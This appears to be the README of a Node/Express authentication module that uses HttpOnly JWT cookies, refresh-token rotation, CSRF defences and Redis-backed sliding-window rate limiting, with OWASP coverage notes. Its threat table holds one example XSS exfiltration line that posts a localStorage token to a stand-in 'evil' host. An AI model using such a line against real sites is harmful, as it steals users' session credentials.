# Cryptographic Session Security: HttpOnly Cookies vs. Stateless JWT in localStorage

A functional, tested authentication module that replaces browser-stored tokens with **signed, HttpOnly, Secure, SameSite cookies**, adds **token rotation, expiry lifetimes and sliding-window rate limiting** (Redis, Upstash, or in-memory), and ships a runnable **rate-limiter demo**.

Stack: Node 20+, Express, `jsonwebtoken` (HMAC-SHA256), Node `crypto`, cookies set via the HTTP `Set-Cookie` header (Express) with a Next.js Cookies-API-compatible edge verifier, Redis / Upstash Redis / in-memory store.

| Brief step | Where it lives |
|---|---|
| 1. Login verifies credentials, issues an HMAC-SHA256 signed JWT | `POST /auth/login` in `src/app.js`; signing in `src/tokens.js` (`jsonwebtoken`, HS256 pinned) |
| 2. Token in an HttpOnly, Secure, SameSite cookie | `__Host-at` (access, **SameSite=Lax** per the brief, `Strict` selectable) and `__Secure-rt` (refresh, Strict, path-scoped) |
| 3. Express / Next.js middleware verifies signature and expiry | `requireAuth` (Express, tested end to end); `src/edge/verifyJwt.js` + `examples/nextjs/middleware.js` (Next.js / Edge, verifier tested) |
| 4. `X-RateLimit-Limit` / `X-RateLimit-Remaining` headers, IP and token throttling | `createAuth()` in `src/app.js`: per-IP **and** per-session limits, headers on every response, `Retry-After` on 429 |
| Deliverable: working rate-limiter demo | `npm run demo` (output below) |

## Quick start

```bash
npm install
npm test            # 61 tests; every scenario runs on the in-memory AND a real Redis backend
npm run demo        # rate limiter demo, no Redis needed
```

```bash
cp .env.example .env     # set SESSION_SECRET (openssl rand -base64 48) and APP_ORIGIN
npm start                # in-memory state unless REDIS_URL / UPSTASH_* is set
```

Redis tests use `TEST_REDIS_URL` (default `redis://127.0.0.1:6390`) and are skipped, not failed, when Redis is unreachable.

### Demo output (`npm run demo`)

```
=== 1. Login issues signed HttpOnly cookies (token never in the body) =
status: 200  body: {"user":{"id":"u_1","name":"Alice"}}
Set-Cookie: __Host-at=eyJhbG...<redacted>; Max-Age=600; Path=/; HttpOnly; Secure; SameSite=Lax
Set-Cookie: __Secure-rt=1Z1-RP...<redacted>; Max-Age=1800; Path=/auth; HttpOnly; Secure; SameSite=Strict

=== 2. Burst of 11 requests (budget: 8 per 4 s per IP) ================
#   status  X-RateLimit-Limit  X-RateLimit-Remaining  Retry-After
1   200     8                  7                      -
...
8   200     8                  0                      -
9   429     8                  0                      4
10  429     8                  0                      4

=== 3. Sliding window frees capacity once old hits age out ============
1   200     8                  7                      -          (after waiting 4.2 s)

=== 4. Brute-force login: 7 wrong passwords for "alice" (limit 5 / 15 min)
1   401     5                  4                      -
...
5   401     5                  0                      -
6   429     5                  0                      900
ok? 429     5                  0                      900        (even the correct password is refused)

=== 5. Automated session-token guessing: 13 forged cookies (demo limit: 10 failures / 60 s)
10  401     10                 0                      -
11  429     10                 0                      60
```

## 1. Why localStorage / sessionStorage is the wrong place for tokens

Web Storage is readable by **any script running in your origin**. There is no access control inside the origin, so the security of the token equals the security of every line of JavaScript on the page. The OWASP Session Management Cheat Sheet says plainly not to store session IDs, tokens or JWTs in `localStorage`/`sessionStorage`, and to prefer HttpOnly cookies.

| Threat | localStorage / sessionStorage token | HttpOnly cookie |
|---|---|---|
| Reflected/stored/DOM XSS reads the token | **Yes**: `fetch('//evil', {body: localStorage.token})`. The token is portable and works from the attacker's machine until it expires | **No**: the browser never exposes the value to JS |
| Compromised npm dependency / third-party script (analytics, chat widget, CDN) | **Yes**, same as XSS, with no vulnerability in your own code needed | Cannot read it |
| Browser extensions with page access | Yes | Cannot read it |
| Token theft is silent and replayable off-device | Yes | Much harder; the attacker must act through the victim's browser |
| CSRF (cross-site request riding ambient credentials) | Not vulnerable (token is not sent automatically) | **Vulnerable by default**, so it needs SameSite + Origin check + custom header (see below) |
| Sensitive profile data cached in storage | Persists on disk, readable by XSS, survives logout if not cleared | Keep it server-side; return it from `/api/me` on demand |

**Honest caveat:** HttpOnly does not stop XSS. An attacker with script execution can still make authenticated requests *from the victim's browser* while the page is open. What it removes is **exfiltration** of the long-lived, portable credential. That turns a persistent account takeover into a bounded, in-browser, detectable attack. Keep CSP strict and dependencies minimal regardless.

## 2. "Stateless JWT" vs. server-side sessions: the real trade-off

*Where the token lives* (cookie vs. storage) is independent of *what the token is* (JWT vs. opaque ID). The common mistake is treating "JWT" as a reason to use localStorage.

- **Pure stateless JWT** cannot be revoked before expiry, so logout is cosmetic and a stolen token is valid for its whole lifetime.
- **Opaque server session ID** is trivially revocable but needs a lookup on every request.
- **This design (hybrid):** a short-lived signed JWT (10 min) verified without a database hit for the signature and claims, plus one cheap lookup of the session family for revocation; and an opaque, single-use refresh token. A stolen access token is worth at most minutes, and logout or theft detection kills it immediately.

If you do not need stateless verification across services, plain server-side sessions with an opaque ID in the same cookie flags are equally secure and simpler.

## 3. What the implementation does

### Using it as a module (`createAuth`)

```js
import { createAuth, TokenService, MemoryTokenStore, MemorySlidingWindow } from './src/index.js';

const tokens  = new TokenService({ keys: [{ kid: 'k1', key: Buffer.from(process.env.SESSION_SECRET) }], store: new MemoryTokenStore() });
const limiter = new MemorySlidingWindow();            // or RedisSlidingWindow / UpstashSlidingWindow
const auth    = await createAuth({ tokens, limiter, users, origin: 'https://app.example.com' });

app.set('trust proxy', 1);                            // behind a proxy, so req.ip is the real client
app.use('/auth', auth.authRouter);                    // POST /login /refresh /logout
app.use('/api', auth.apiIpLimiter);                   // per-IP budget + X-RateLimit-* headers
app.use('/api/sessions', auth.sessionsRouter);        // list / revoke / revoke-all
app.get('/api/private', auth.requireAuth, (req, res) => res.json({ user: req.auth.sub }));
app.use(auth.errorHandler());
```

`src/app.js` (`createApp`) is a complete example wiring; `npm start` and the tests run it.

### Cookies

| Cookie | Flags | Why |
|---|---|---|
| `__Host-at` (access JWT, 10 min) | `HttpOnly; Secure; SameSite=Lax` (or `Strict`); `Path=/`; no `Domain` | `__Host-` forces Secure, Path=/, no Domain, so sibling subdomains cannot overwrite it (cookie tossing) |
| `__Secure-rt` (refresh) | `HttpOnly; Secure; SameSite=Strict; Path=/auth` | Sent only to `/auth/*`, only by POSTs, so it never rides on ordinary navigation or API calls |

Tokens are never in response bodies, URLs, or logs; the server reads credentials only from cookies.

**Lax vs. Strict.** The brief specifies `SameSite=Lax`, which is the default for the access cookie: cookies are still sent on top-level GET navigations (a link from an email lands you logged in). OWASP prefers `Strict` where the UX allows it; set `COOKIE_SAMESITE=strict` or `createApp({ sameSite: 'Strict' })`. Because Lax is not a CSRF defence on its own, every state-changing route also enforces the CSRF checks below. `SameSite=None` is deliberately not supported.

### Signing (`src/tokens.js`)

- **HMAC-SHA256 (HS256)** via `jsonwebtoken`, secret of at least 32 bytes, **algorithm pinned on verify** (`algorithms: ['HS256']`), which defeats `alg: none` and algorithm-confusion attacks (tested).
- Validates `iss`, `aud`, `exp`, with 5 s clock tolerance. Unique `jti` per token. Claims carry only `sub`, `sid` (session id) and standard fields: no PII (a JWT payload is readable by anyone who holds it).
- **Key rotation:** tokens carry a `kid`. Set a new `SESSION_SECRET`, move the old value to `SESSION_SECRET_PREV`; old access tokens keep verifying until they expire (≤10 min), then remove the old key.
- With several independent verifiers, prefer asymmetric signing (EdDSA/ES256) so verifiers cannot mint tokens.

### Lifetimes, rotation and reuse detection

| Setting | Default | Env var | Meaning |
|---|---|---|---|
| Access token | 10 min | `ACCESS_TTL_SEC` | JWT lifetime; also how long a stolen access token is useful |
| Idle timeout | 30 min | `SESSION_IDLE_SEC` | Refresh token lifetime; unused sessions need a new login |
| Absolute timeout | 8 h | `SESSION_ABSOLUTE_SEC` | Hard cap regardless of activity, enforced on **every** request |

These defaults follow the OWASP ranges for a low-risk application (idle 15–30 min, absolute timeout of hours). For high-value apps use something like `ACCESS_TTL_SEC=300 SESSION_IDLE_SEC=600 SESSION_ABSOLUTE_SEC=14400`. Note that idle timeout is enforced when the refresh token is used, so its effective granularity is the access-token lifetime.

Every `/auth/refresh` consumes the refresh token and issues a new pair. If a **used** refresh token is presented again, someone has a copy, so the entire session family is revoked and both attacker and victim must log in again (tested). Logging in while carrying an existing session destroys the old one (session-fixation defence: a fresh identifier after authentication).

**Concurrent tabs.** Two tabs refreshing at the same instant would otherwise trip reuse detection. Two mitigations:

- Client side (`client/session-client.js`): one in-flight refresh per tab plus a Web Locks lock across tabs. Preferred, because it costs no security.
- Server side, opt-in: `reuseGraceMs` / `REFRESH_REUSE_GRACE_MS` (default `0` = strict). Trade-off: for those milliseconds a stolen token can also be spent. A replay outside the window still revokes the family (tested).

### CSRF (required because cookies are ambient)

`SameSite` → exact `Origin` match when present → mandatory custom `X-CSRF` header (cross-origin requests with custom headers need a CORS preflight, which this server never approves). All state-changing routes use it.

### Rate limiting (`src/rateLimiter.js`)

**Sliding-window log**, not fixed-window: each accepted hit's timestamp is stored and only those inside the trailing window are counted, so the limit holds over *any* interval (a fixed window allows 2× the limit across a boundary; tested). Three backends behind one `hit()` interface:

- `MemorySlidingWindow`: single process, periodic sweep of idle keys.
- `RedisSlidingWindow`: a sorted set per key; trim/count/add/reset-time in **one Lua script**, so concurrent requests and multiple instances cannot race past the limit. Works with Upstash's `rediss://` TCP endpoint too.
- `UpstashSlidingWindow`: the same script over Upstash's REST API (`@upstash/redis`), for serverless/edge runtimes without TCP. *Tested through a shim that exposes Upstash's `eval(script, keys, args)` signature on top of a real Redis; a live Upstash database was not available, so the HTTP transport itself is untested.*

**Response headers.** Every response from a limited route carries `X-RateLimit-Limit`, `X-RateLimit-Remaining` and `X-RateLimit-Reset` (seconds until a slot frees), and 429s add `Retry-After`. When several limiters apply, the headers describe the **most restrictive** one, i.e. the budget that will run out first.

| Limiter key | Default | Stops |
|---|---|---|
| `login:ip` | 20 / 5 min | credential stuffing from one source |
| `login:pair` (IP + account) | 5 / 15 min | password guessing against one account; an attacker only locks **themselves** out |
| `login:acct` (all IPs) | 20 / hour | distributed guessing against one account |
| `refresh:ip` | 30 / 5 min | refresh-token guessing/abuse |
| `api:ip` | 120 / min | scraping, ID enumeration |
| `api:sid` (per session/token) | 60 / min | a single stolen or runaway session |
| `authfail:ip` | 20 / 10 min | automated guessing of session tokens (every invalid token counts) |

**Sliding window vs. token bucket.** The brief mentions an IP/token bucket. A token bucket tolerates bursts up to its capacity and then refills smoothly; a sliding window enforces a hard cap over every window, which is the right shape for login and guessing protection. Both are keyed per IP and per session token here. If you want burst-tolerant API throttling, a token bucket can be dropped in behind the same `hit()` interface.

**Trade-offs to decide consciously**

- Account lockout as denial of service is addressed by keying the tight limit on `(IP, account)` and keeping the cross-IP ceiling loose (tested: an attacker hammering `alice` is throttled while Alice still logs in from her own IP). A determined distributed attacker can still push the ceiling and inconvenience the user, so add CAPTCHA/step-up and user notification on top.
- Behind a proxy/CDN set `trust proxy` correctly, or every client appears as the proxy IP (everyone throttled) or `X-Forwarded-For` is spoofable (nobody throttled).
- IPv6: consider limiting by /64 rather than per address.
- The real defence against token guessing is entropy (refresh tokens are 256-bit CSPRNG values, and JWTs are HMAC-signed); the limiter bounds cost, noise and scanning.

### Token store and Redis (`src/stores.js`)

State lives behind one async interface with two backends: `MemoryTokenStore` (dev/tests) and `RedisTokenStore` (production). Access tokens remain stateless to verify; the store holds refresh-token records and session "families".

| Redis key | Type | Content | TTL |
|---|---|---|---|
| `sess:rt:<sha256>` | hash | sub, family, used, usedAt, exp (**only the hash of the token is stored**) | refresh expiry |
| `sess:fam:<id>` | hash | sub, revoked, absoluteExp, createdAt, lastUsedAt, ip, ua | absolute session lifetime (revoked families stay denied until then) |
| `sess:uf:<sub>` | set | family ids for "log out everywhere" / session list | absolute lifetime |

- **Rotation is one Lua script**: check, mark used, mint the successor and update `lastUsedAt` happen atomically, so a refresh token cannot be double-spent by concurrent requests or two app instances. Test: 20 parallel refreshes with one token yield exactly one success, on both backends.
- **Strict mode really is strict.** An early version of the grace check used `now - usedAt <= grace`; with `grace = 0` two requests in the same millisecond satisfied `0 <= 0` and 5 of 20 concurrent refreshes succeeded on Redis. The grace path now requires `grace > 0`. Likewise the in-memory store once ignored the absolute timeout on access-token checks; a test caught that too. Keep these tests in CI.
- **Fails closed**: if the store is unreachable, `verifyAccess` throws and the request gets a 500; a valid-looking JWT is never accepted without the revocation check.
- **Redis Cluster**: the rotate script derives the family key from data it reads, so run it on a single shard or give all session keys a common hash tag (`prefix: '{sess}:'`).
- **Clock skew**: `now` is supplied by the app instance. Keep instances NTP-synced, or move the timestamp into the script with `redis.call('TIME')`.
- **Upstash**: for shared sessions use Upstash's `rediss://` endpoint as `REDIS_URL` (it serves both store and limiter). `UPSTASH_REDIS_REST_*` alone configures REST **rate limiting only**; sessions then stay in memory and the server logs a warning.

### Next.js / Edge

`src/edge/verifyJwt.js` verifies HS256 tokens with Web Crypto only (no Node APIs, no dependencies), so it runs in Next.js `middleware.js`, Vercel Edge, Cloudflare Workers and Deno, where `jsonwebtoken` cannot. It pins HS256, selects the key by `kid`, uses constant-time `crypto.subtle.verify`, requires `exp`, and checks `nbf`, `iss`, `aud`. It is tested against tokens minted by the real `TokenService`, including tampered, wrong-key, `alg: none`, wrong-algorithm, expired and malformed tokens.

It **cannot see revocations**, so treat it as a cheap first filter at the edge and let the API (`requireAuth`) make the authoritative decision. `examples/nextjs/middleware.js` shows the wiring with the Next.js Cookies API (`request.cookies`); Next.js itself is not a dependency, so that example file is illustrative and not executed by the tests.

### Session management, events and logout

- `GET /api/sessions` lists live sessions (device UA, IP, created, last used, `current`); `DELETE /api/sessions/:id` revokes one (only the caller's own, otherwise 404: no IDOR); `POST /api/sessions/revoke-all` revokes everything.
- `POST /auth/logout` revokes the session server-side (so a stolen copy dies too), expires both cookies, and sends `Clear-Site-Data: "cookies", "storage"` to drop cookies and any Web Storage left behind.
- `TokenService` emits `refresh_reuse_detected` (token-theft signal, logged at `warn`), `refresh_reuse_within_grace` and `sessions_revoked_all` through `onEvent`; `server.js` writes them as JSON lines (`security_event: true`) for a SIEM.

### Limiter outage policy (`ResilientLimiter`)

"What happens when Redis is down" is a security decision. `login:*` and `refresh:*` **fail closed** (HTTP 429, so brute-force protection cannot be bypassed by taking Redis down); everything else falls back to a per-instance in-memory limiter. Calls to the shared limiter time out after 250 ms. Trade-off: a Redis outage also blocks logins; if availability matters more, remove `login:` from `failClosedPrefixes`.

### Other hardening

Passwords hashed with scrypt; unknown usernames burn equal CPU (no user-enumeration timing difference) and get the same `invalid_credentials` response; 10 KB body limit with clean 400/413 errors; async handler errors are caught (no hanging requests, no stack traces leaked); `Cache-Control: no-store`, strict CSP, HSTS, `nosniff`, `Referrer-Policy: no-referrer`.

## 4. OWASP Session Management Cheat Sheet: coverage

Checked against the [OWASP Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html).

| Recommendation | Status | Notes |
|---|---|---|
| Generic cookie names (not framework defaults) | Met | `__Host-at`, `__Secure-rt` |
| ≥64-bit entropy, CSPRNG; custom IDs ≥128 bits | Met | refresh token is 256-bit CSPRNG; the JWT is HMAC-signed, not guessable |
| No sensitive data/PII in the identifier | Met | claims: `sub`, `sid`, `jti`, standard fields |
| Accept only server-issued IDs; treat input as untrusted | Met | signature + live session lookup; failures are throttled and counted |
| `Secure`, `HttpOnly`, explicit `SameSite` (Strict preferred, Lax allowed, never None) | Met | Lax default per the brief; `Strict` selectable |
| SameSite is not a CSRF replacement | Met | Origin check + custom header |
| `__Host-` prefix, no `Domain`, narrow `Path` | Met | access cookie `__Host-`; refresh uses `__Secure-` because a narrow `Path=/auth` is incompatible with `__Host-` |
| Prefer non-persistent cookies | Partial | cookies carry `Max-Age` equal to the server timeout; omit it for session-only cookies |
| Server-side invalidation (deleting the cookie is not enough) | Met | session families are revoked in the store |
| New ID after login; destroy the old one | Met | login mints a new family and revokes the carried session |
| New ID / re-auth on privilege change, password change, recovery | Partial | `revoke-all` exists; automatic step-up and re-auth are on the roadmap |
| Idle timeout (2–5 min high value, 15–30 min low risk) | Met | 30 min default, configurable |
| Absolute timeout, enforced server-side | Met | 8 h default, checked on every request |
| ID rotation mid-session with a short grace period | Met | single-use refresh rotation; optional `reuseGraceMs` |
| Logout invalidates server-side and clears client state | Met | `/auth/logout` + `Clear-Site-Data`; the visible logout button is your UI |
| Concurrent-session policy, listing, remote termination | Partial | list, revoke one, revoke all; no maximum-concurrent-sessions cap |
| HTTPS throughout, HSTS | Partial | HSTS header is set; TLS termination is yours |
| `Cache-Control: no-store` on sensitive responses | Met | |
| Never keep tokens in `localStorage`/`sessionStorage` | Met | by design; the client helper never touches a token |
| Session IDs only via cookies (never URLs) | Met | |
| Detect guessing / brute force | Met | `authfail:ip`, login limiters, reuse-detection events |
| Binding to IP / User-Agent as a signal | Partial | stored and listed per session; not yet used for decisions |
| Log session lifecycle events; hash IDs in logs | Partial | creation, reuse, revoke-all are logged (by session family id, not the credential); add renewal, expiry, logout and privilege-change events |

## 5. Configuration reference

See `.env.example`. Main settings: `SESSION_SECRET` (required, ≥32 bytes), `SESSION_SECRET_PREV`, `APP_ORIGIN`, `COOKIE_SAMESITE` (`lax`|`strict`), `ACCESS_TTL_SEC`, `SESSION_IDLE_SEC`, `SESSION_ABSOLUTE_SEC`, `REFRESH_REUSE_GRACE_MS`, `REDIS_URL`, `UPSTASH_REDIS_REST_URL` / `UPSTASH_REDIS_REST_TOKEN`, `TRUST_PROXY`.

## 6. Running with Docker and CI

```bash
cp .env.example .env     # SESSION_SECRET, APP_ORIGIN, REDIS_PASSWORD
docker compose up --build
```

The compose file publishes the app on `127.0.0.1:3000` only and does not publish Redis. Put a TLS-terminating proxy in front (cookies are `Secure`). The container runs as the unprivileged `node` user with a read-only filesystem and all capabilities dropped; `GET /healthz` is the liveness probe. *The Docker files were written but not built in the authoring environment (no Docker daemon); the CI `docker` job builds and smoke-tests the image.*

`.github/workflows`: `ci.yml` (tests on Node 20 and 22 against a Redis service container, the demo as a smoke test, `npm audit` on production dependencies, Docker build + `/healthz` check), `codeql.yml` (CodeQL `security-extended`), `dependabot.yml` (npm, Actions, Docker). After publishing, enable private vulnerability reporting, secret scanning with push protection, and branch protection requiring the CI checks (see `SECURITY.md`).

## 7. Production checklist

- TLS everywhere; set `TRUST_PROXY` to your proxy count.
- Set `REDIS_URL` (or Upstash `rediss://`) so sessions and rate limits are shared and survive restarts; Redis with TLS + ACLs on a private network.
- Secrets in a secret manager; rotate on a schedule and after any suspected exposure (`SESSION_SECRET_PREV` makes it seamless).
- Serve the SPA and API from the same site so SameSite works; cross-site deployments need `SameSite=None` (unsupported here) plus a stronger CSRF design and a CORS allow-list, which materially weakens this model.
- Route `refresh_reuse_detected` events to alerting.
- A strict CSP (no inline script, SRI for third-party scripts) on the page host is your primary XSS control.
- Replace the demo user store in `src/server.js`.

## 8. Roadmap

1. **Strict CSP + Trusted Types + SRI** on the app that serves your SPA (outside this API).
2. **Step-up authentication** (WebAuthn/passkeys or TOTP) for sensitive actions; trigger `revoke-all` on password/MFA changes; re-auth on recovery.
3. **Alerts and fuller lifecycle logging**: renewal, expiry, logout, privilege-change events; page on reuse detection and limiter outages; email on new-device login.
4. **Device/anomaly signals**: you already store IP and UA per session; add coarse country/ASN/UA-family checks to require step-up (avoid hard IP binding).
5. **Max concurrent sessions** policy and an optional session-only cookie mode (no `Max-Age`).
6. **Asymmetric signing** (EdDSA/ES256) if several services verify tokens.
7. **Credential hygiene**: breached-password check, Argon2id, rate-limited recovery/MFA endpoints.
8. **Redis `TIME` in the rotate script** if instances may have clock skew; hash tags for Cluster; a live Upstash integration test in CI.
9. **Pen-test checklist**: XSS in every page rendering user data, CSRF on every state-changing route, subdomain takeover (relevant to the `__Host-` prefix), token leakage in logs/analytics.

## Files

- `src/app.js`: `createAuth` (routers, `requireAuth`, CSRF, rate-limit headers) and `createApp` (example wiring)
- `src/tokens.js`: HS256 JWT signing/verification (`jsonwebtoken`), refresh rotation, reuse detection, events
- `src/stores.js`: `MemoryTokenStore` and `RedisTokenStore` (atomic Lua rotation)
- `src/rateLimiter.js`: sliding window (memory, Redis, Upstash REST) and `ResilientLimiter`
- `src/edge/verifyJwt.js`: Web Crypto HS256 verifier for Next.js/Edge
- `src/passwords.js`, `src/server.js`, `src/index.js`
- `client/session-client.js`: browser helper (CSRF header, single-flight refresh, cross-tab lock)
- `demo/rate-limit-demo.js`: the runnable demo
- `examples/nextjs/middleware.js`: Next.js wiring example
- `test/`: 61 tests (each scenario on both backends, plus limiter, concurrency and edge-verifier tests)
- `Dockerfile`, `docker-compose.yml`, `.env.example`, `.github/`, `SECURITY.md`, `LICENSE` (MIT)
